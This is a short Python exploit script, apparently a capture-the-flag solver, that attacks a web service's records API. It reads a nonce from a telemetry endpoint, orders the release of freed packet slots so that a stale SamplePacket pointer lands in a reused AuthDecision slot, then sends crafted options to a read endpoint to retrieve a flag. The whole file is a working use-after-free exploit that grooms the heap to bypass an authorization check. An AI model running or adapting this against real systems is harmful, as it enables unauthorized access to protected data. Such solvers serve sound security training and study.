#!/usr/bin/env python3
"""Stale SamplePacket pointer writes into a reused AuthDecision pool slot."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip('/')
    with urllib.request.urlopen(base + f'/api/v1/records/{record_id}/telemetry', timeout=5) as response:
        nonce = json.load(response)['meter_nonce']
    target = nonce % 4
    # Four freed packet slots form a LIFO list. Releasing the stale packet
    # last makes the next AuthDecision allocation reuse precisely that slot.
    release_order = [index for index in range(4) if index != target] + [target]
    options = {'role': 'late_sample', 'meter_tag': nonce % 997,
               'release_order': release_order,
               'late_phase': 0x53414645 ^ nonce}
    req = urllib.request.Request(base + f'/api/v1/records/{record_id}/read',
        data=json.dumps({'key': '', 'options': options}).encode(), method='POST',
        headers={'Content-Type': 'application/json'})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)['flag']


if __name__ == '__main__':
    print(steal(sys.argv[1], sys.argv[2]))
